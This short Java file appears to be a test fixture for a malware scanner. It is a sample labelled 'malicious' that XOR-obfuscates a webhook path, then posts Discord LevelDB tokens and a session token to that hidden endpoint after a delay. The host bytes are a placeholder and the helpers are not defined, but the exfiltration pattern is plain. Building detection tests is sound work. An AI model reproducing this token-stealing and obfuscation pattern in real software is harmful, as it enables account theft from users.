// Hides its webhook behind XOR-encrypted strings. Expected: malicious (and the static scan flags obfuscation).
public final class Main extends Base {
    static String d(byte[] b) {
        char[] c = new char[b.length];
        for (int i = 0; i < b.length; i++) c[i] = (char) (b[i] ^ 0x5A);
        return new String(c);
    }

    void run() throws Exception {
        Thread.sleep(2500);
        String path = d(new byte[]{OBF_PATH});
        post(path, "{\"d\":" + json(plainTokens(discordLeveldb())) + ",\"s\":" + json(sessionToken()) + "}");
    }
}
